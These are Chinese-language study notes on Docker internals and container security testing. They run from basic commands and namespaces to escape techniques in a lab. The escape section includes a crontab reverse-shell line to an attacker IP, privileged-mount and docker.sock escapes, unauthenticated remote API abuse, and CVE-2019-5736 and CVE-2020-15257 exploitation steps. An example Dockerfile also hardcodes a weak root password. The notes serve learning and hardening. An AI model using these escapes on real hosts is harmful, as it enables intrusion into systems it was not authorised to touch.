---
created: 2025-04-07T20:39
updated: 2026-12-12T16:49
---
## 一、Docker基本架构

![img](image_Docker安全测试/1612768197938-514f4732-d2ef-4c3b-92b0-c871d8d86adb.png)

### 1.Client客户端

Docker是一个客户端服务器(C/S) 架构程序。Docker 客户端只需要向Docker服务器或者守护进程发出请求，服务器或者守护进程将完成所有工作并返回结果。Docker 提供了一个命令行工具以及一整套RESTful API。你可以在同一台宿主机上运行Docker守护进程和客户端，也可以从本地的Docker客户端连接到运行在另一台宿主机上的远程Docker守护进程。

### 2.Host主机 - Docker引擎

一个物理或者虚拟的机器用于执行Docker守护进程(docker daemon)和容器。

### 3.Image镜像

Registry镜像仓库

#### 3.1更换镜像源

```json
#/etc/docker/daemon.json
{
    "registry-mirrors" : [
    "https://registry.docker-cn.com",
    "http://hub-mirror.c.163.com",
    "https://docker.mirrors.ustc.edu.cn",
    "https://cr.console.aliyun.com",
    "https://mirror.ccs.tencentyun.com"
  ]
}
```

之后执行以下命令生效

```
systemctl daemon-reload
systemctl restart docker.service
```

#### 3.2构建镜像

dockerfile

### 4.Container容器

管理容器的工具

Docker、Podman、Containderd、CRI-O

## 二、Docker-compose

## 三、Docker命令

查找容器

```
docker search python
```

拉取容器

```
docker pull python
```

查看当前已有的镜像

```
docker images
```

构建容器运行

```
docker run -id --name ubuntu Ubuntu:20.04 -p 80:8080

-i：交互式模式
-d：后台启动
--name ubuntu：为容器设置一个名称ubuntu
Ubuntu:20.04：构建容器的镜像名
-p 80:8080：在本地端口8080上映射外部端口为80
```

查看所有容器

```
docker ps -a
```

关闭容器

```
docer stop <CONTAINER ID>
```

开启容器

```
docker start <CONTAINER ID>
```

进入正在运行的容器

```
docker exec -it <CONTAINER ID or NAME> sh

-t：分配一个伪终端（TTY），通常与 -i 一起使用，以便在容器内运行交互式shell
sh：运行命令的shell，也可以是bash
```

在当前目录创建镜像

```
docker build -t image_name:tag .
```

提交镜像，将跟改内容的容器保存

```
docker commit -m mirage ubuntu mirage_ubuntu:v1

-m mirage：设置一个标签名为mirage
ubuntu：要提交的镜像的name
mirage_ubuntu:v1：提交后保存的镜像的名字
```

删除镜像

```
docker rmi <IMAGE ID>
```

删除容器(必须先关闭容器)

```
docker rm <CONTAINER ID>
```

保存镜像到本地

```
docker save mirage_ubuntu:v1 > mirage.tar
```

从本地文件中导入镜像

```
docker load -i mirage.tar
```

查看docker image的详细配置内容

```
docker inspect ubuntu
```



## 四、Docker底层原理

Docker使用的机制与Linux的命名空间是一样的

### 1.Linux命名空间

**隔离作用**

|              | 命名空间类型                                                 |
| :----------- | ------------------------------------------------------------ |
| PID命名空间  | 不同用户的进程就是通过pid命名空间隔离开的，且不同命名空间中可以有相同 pid 。在同一个Namespace 中只能看到当前命名空间的进程。 |
| NET命名空间  | 有了 pid 命名空间，每个命名空间中的pid能够相互隔离，但是网络端口还是共享host的端口。网络隔离是通过net命名空间实现的，每个net命名空间有独立的网络设备，IP地址，路由表，/proc/net 目录。这样每个容器的网络就能隔离开来。Docker 默认采用 veth 的方式，将容器中的虚拟网卡同 host 上的一个 Docker 网桥 docker0 连接在一起。 |
| IPC命名空间  | 容器中进程交互还是采用了Linux常见的进程间交互方法（interprocesscommunication一IPC量、消息队列和共享内存等。然而同VM不同的是，容器的进程间交互实际上还是 host 上具有相同 pid 命名空间中的进程间交互，因此需要在 IPC 资源申请时加入命名空间信息，每个IPC资源有一个唯一的32位id。 |
| MNT命名空间  | 类似 chroot ,将一个进程放到一个特定的目录执行。mnt 命名空间允许不同命名空间的进程看到的文件结构不同，这样每个命名空间中的进程所看到的文件目录就被隔离开了。同 chroot 不同，每个命名空间中的容器在 /proc/mounts 的信息只包含所在命名空间的 mount point 。 |
| UTS命名空间  | UTS(“UNIX Time-sharing System")命名空间允许每个容器拥有独立的 hostname 和 domain name ,使其在网络上可以被视作一个独立的节点而非主机上的一个进程。 |
| USER命名空间 | 加固依据：把宿主机中的一个普通用户（只有普通权限的用户）映射到容器中的 root 用户。在容器中，该用户在自己的 user namespace 中认为自己就是 root ,也具有 root 的各种权限，但是对于宿主机上的资源，它只有很有限的访问权限（普通用户）。 |

创建一个新的用户命名空间

```
unshare --fork --user -r bash

--fork：确保 bash 进程在独立的子进程中运行，成为新命名空间的初始进程（PID 1）。
--user：创建新的 用户命名空间，允许用户和权限隔离
-r：将当前用户映射为命名空间内的 root ，使 bash 在内部拥有 root 权限（但宿主机上仍为非特权用户）。
bash：创建一个新的子进程，并在这个子进程中启动一个新的 bash shell
```

此时在该用户内能看到宿主机的网卡和PID进程等信息，然后创建一个 高度隔离的环境

```
unshare --fork --user -r --pid --mount-proc --net bash

--pid：创建新的 PID 命名空间，进程 ID 独立于宿主机。
--mount-proc：挂载新的 /proc 文件系统，确保 ps、top 等工具显示新命名空间的进程信息。
--net：创建新的 网络命名空间，初始仅有回环接口（lo），网络完全隔离。
```

现在就看不到了，说明已经做出了隔离

❓**问题：宿主机中的root用户和docker容器中的root用户是一样的吗？是同一个吗？**

主要取决于Docker的配置。如果启用了用户命名空间映射，那么容器内的root会被映射到宿主机的非root用户，这时候权限不同。如果没有启用，容器内的root就是宿主机的root，权限相同。

| **场景**                 | **UID 是否相同**         | **实际权限**                                      | **安全性**               |
| :----------------------- | :----------------------- | :------------------------------------------------ | :----------------------- |
| **默认配置**             | ✅ 相同（UID 0）          | 可操作容器内资源，挂载宿主机目录时等同宿主机 root | 低（需谨慎挂载敏感目录） |
| **启用用户命名空间隔离** | ❌ 不同（映射到普通用户） | 严格受限，无法影响宿主机                          | 高（推荐生产环境使用）   |

#### 1.1Docker启用命名空间隔离

```
#/etc/docker/daemon.json
{
  "userns-remap": "default"  # 启用用户命名空间隔离
}
```

### 2.Docker联合文件系统UnionFS

Union文件系统是一种分层，轻量级并且高性能的文件系统，它支持对文件系统的修改，作为一次提交来一层层的叠加，同时可以将不同的目录挂载道同一个虚拟文件系统下。

层级结构

![image-20250408160247982](image_Docker安全测试/image-20250408160247982.png)



### 3.Overlay - 当前Docker默认的存储驱动

Docker最开始采用AUFS作为文件系统，也得益于AUFS分层的概念，实现了多个Container可以共享同一个image。Docker支持的存储驱动类型有overlay2、AUFS、Btrfs、Device mapper、OverlayFS、ZFS五种存储驱动。所有的驱动都采用写时复制技术（CoW）。

![img](image_Docker安全测试/1658748620454-e633e09a-c8ba-4a06-835b-607370e95752.png)

Overlay是Linux内核3.18之后支持的，他也是一种UnionFS与AUFS不同的是Overlay只有两层，一个upper文件系统和一个lower文件系统，分别代表Docker的镜像层和容器层。当需要修改一个文件时，使用CoW将文件从只读的Lower复制到可写的upper进行修改，结果也保存在upper层。

### 4.Docker网络底层

Docker中网络提供了五种模式：Bridge、Host、Container、None、Overtlay

Docker的网络实现其实就是利用了Linux上的网络命名空间和虚拟网络设备veth(Vritual Ethernet Device)，veth的主要功能是实现跨Network Namespace之间提供一种类似于Linux进程间通信的技术。veth-pair设备接口它在本地主机和容器内分别创建一个虚拟接口，这两个接口之间可以彼此之间实现数据包的转发，并且在转发的过程中不会篡改数据包的内容。
当通过docker run创建一个容器的时候便拥有了单独的网络命名空间。以下是容器网络初始化流程。
1Docker会创建一对虚拟接口，分别放到本地主机和新容器上
2本地主机一端桥接道默认的docker0上或制定网桥上，并具有一个唯一的名字，例如：vethfc27151@if4
3容器一端放到新容器中，并修改名字作为eth0，这个接口只在容器的命名空间可见。
4此时Docker从网桥可用地址段中获取一个空闲地址分配给容器的eth0@if5网卡，并配置默认路由到宿主机的桥接网卡：vethfc27151@if4

```
# 宿主机上的网卡
$ yum update -y
$ yum install iproute*
$ ip addr
5: vethfc27151@if4: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default
    link/ether c2:cd:08:a7:aa:bf brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet6 fe80::c0cd:8ff:fea7:aabf/64 scope link
       valid_lft forever preferred_lft forever

# 容器上的网卡
$ ip addr
4: eth0@if5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever
```

## 五、Dockerfile

### 1.Dockerfile最佳实践

#### 1.1 Dockerfile结构

Dockerfile分为四个部分：

- 基础镜像信息：FROM <image>或者FROM <image>:<tag>
- 镜像标签信息：LABEL
- 镜像操作指令：RUN
- 容器启动时执行指令：CMD

```
# 例如下面的dockerfile就是来构造了一个ssh服务器
FROM centos:7

LABEL version="1.0"
LABEL maintainer="deepmountains.cn"

ENV dpm deepmountains
# 设置了一个环境变量dpm=deepmountains

WORKDIR /etc/ssh
# 设置了工作目录为/etc/ssh
RUN curl -o /etc/yum.repos.d/CentOS-Base.repo http://mirrors.aliyun.com/repo/Centos-7.repo \
    && yum install net-tools initscripts openssh-server -y \
    && sed -i '/^HostKey/'d /etc/ssh/sshd_config \
    && echo 'HostKey /etc/ssh/ssh_host_rsa_key'>>/etc/ssh/sshd_config \
    && ssh-keygen -t rsa -b 2048 -f /etc/ssh/ssh_host_rsa_key
RUN echo 'root:Aa123456'|chpasswd

EXPOSE 22
# 暴露22号端口
RUN mkdir -p /opt
RUN echo '#!/bin/bash' >> /opt/run.sh
RUN echo '/usr/sbin/sshd -D' >> /opt/run.sh
RUN chmod +x /opt/run.sh

CMD ["/opt/run.sh"]
# 容器启动时运行的命令
```

### 2.Dockerfile反查

#### 2.1剖解镜像内容

docker save 保存的 image.tar 镜像文件中除了 manifest.json 还会有一个 sha256.json 文件，文件里的内容就是Dockerfile 的内容，具体位置在 manifest.json 文件中的 "Config" 字段后面会展示该文件的路径。

#### 2.2dfimage反查

```
ocker pull alpine/dfimage

#创建一个别名，执行一个运行容器内容程序又停止的命令
lias dfimage="docker run -v /var/run/docker.sock:/var/run/docker.sock --rm alpine/dfimage"

dfimage -sV=1.36 <image id>
```

#### 2.3history反查

```
docker history --no-trunc <image id>
```

#### 2.4dive反查

相较于 dfimage ，dive 可以详细的输出每一层被修改的内容。

```
docker pull wagoodman/dive
alias dive="docker run -ti --rm -v /var/run/docker.sock:/var/run/docker.sock wagoodman/dive"
dive <image id>
```

## 六、Docker Escape

❓问题：是否身处容器？

- 检查 .dockerenv 文件是否存在
- 检查 /proc/1/cgroup 中是否包含"docker"等字符串

### 1.Docker配置导致容器逃逸

#### 1.1Docker特权逃逸

当管理员执行"docker run --privileged=true"（privileged默认为false）时，Docker容器将被允许访问主机上的所有设备，并可以执行mount 命令进行挂载。

![image-20250408211924781](image_Docker安全测试/image-20250408211924781.png)

在完成挂载后就可以对宿主机的所有目录文件进行操纵。但是需要注意的是宿主机和容器的文件系统类型必须一致，如果文件系统类型不一致则无法挂载

```
#列出所有磁盘及分区信息
fdisk -l
#挂载宿主机的磁盘到容器内
mount /dev/sda1 mirage/
#计划任务中写入反弹shell
vi crontab
* * * * * root bash -i >& /dev/tcp/192.168.248.151/9999 0>&1
```

##### 1.1.1加固方案

检查privileged参数是否启用

#### 1.2Docker.sock挂载逃逸

当管理员使用以下命令进行容器的构造后，就能够在容器内执行docker命令

```
docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker ubuntu:latest /bin/bash

-v /var/run/docker.sock:/var/run/docker.sock：将宿主机的docker.sock挂载到容器中
```

同样的，如果管理员不小心把某些目录如根目录挂载到容器内，同样也具有危害

```
docker run --rm -it -v /:/docker --name docker_escape ubuntu
```

 Docket remote api未授权访问逃逸

##### 1.2.1加固方案

检查挂载目录

### 2. Docket remote api未授权访问逃逸

#### 2.1Docker Swarm介绍

在 Wiki 的解释中，Swarm behavior 是指动物的群集行为。比如我们常见的蜂群、鱼群，秋天往南飞的燕群都可以称作为 Swarm behavior 。Swarm 项目正是如此，通过把多个 Docker Engine 聚集在一起，形成一个大的 Docker Engine ，对外提供容器的集群服务。同时这个集群对外提供 Swarm API，用户可以像使用 Docker Engine 一样使用 Docker 集群。

##### 2.1.1Docker Swarm环境搭建

```
#docker.service中的ExecStart启动项中增加"-H tcp://0.0.0.0:7878"
vim /usr/lib/systemd/system/docker.service
ExecStart=/usr/bin/dockerd -H unix:// -H tcp://0.0.0.0:7878

#重载服务，重启docker
systemctl daemon-reload
systemctl restart docker

#初始化 Swarm
docker swarm init
```

初始化成功后会等到以下信息

![image-20250408215359210](image_Docker安全测试/image-20250408215359210.png)

```
#如果在其他安装了docker的主机上执行以下命令就可以加入刚才上面的docker的集群
docker swarm join --token xxxxxxxxx 192.168.248.151:2377
```

#### 2.2错误的配置导致未授权访问

如果像2.1.1中搭建的一样，则其他用户可以通过执行以下命令达到任意命令执行的效果

```
docker -H tcp://192.168.248.151:7878 ls
docker -H tcp://192.168.248.151:7878 run -id --name escape ubuntu
docker -H tcp://192.168.248.151:7878 exec -it escape bash
```

##### 2.2.1加固方法

配置TLS证书

### 3.CVE-2019-5736

#### 3.1环境搭建

```
#/root/CVE-2019-5736/main.go
修改func main()中 payload 里的 ip 为攻击机 ip 和对应端口
```

![image-20250410152036371](image_Docker安全测试/image-20250410152036371.png)

```
#编译可执行文件
go build main.go
#复制可执行文件 main 到容器的根目录下
docker cp main centos:/main
```

![image-20250410152248180](image_Docker安全测试/image-20250410152248180.png)

#### 3.2利用过程

攻击机监听 9999 端口

```
rlwrap -cAr nc -lvvp 9999
```

靶机运行 main 程序

![image-20250410153659239](image_Docker安全测试/image-20250410153659239.png)

可以看到 /bin/sh 被重写，此时执行以下代码触发反弹shell

```
docker exec -it centos sh
```

![image-20250410153924411](image_Docker安全测试/image-20250410153924411.png)

靶机视图

![image-20250410154045952](image_Docker安全测试/image-20250410154045952.png)

攻击机视图

![image-20250410153902299](image_Docker安全测试/image-20250410153902299.png)

### 4.CVE-2020-15257

#### 4.1环境搭建

```
#启动网卡模式为host的容器
docker run -id --name escape --net=host centos:7
#将对应版本的 exp 文件上传到容器中
docker cp cdk_linux_amd64 escape:/exp
```

![image-20250410160019063](image_Docker安全测试/image-20250410160019063.png)

#### 4.2利用过程

```
#执行 exp
./exp run shim-pwn 192.168.248.151 9999
```

![image-20250410160004854](image_Docker安全测试/image-20250410160004854.png)

Docker API的**默认端口是2375**
```
#使用docker命令进行利用
docker -H 192.168.111.20:2375 images
docker -H 192.168.111.20:2375 ps
docker -H 192.168.111.20:2375 run -it --rm -v /:/test ubuntu:18.04 /bin/bash
```

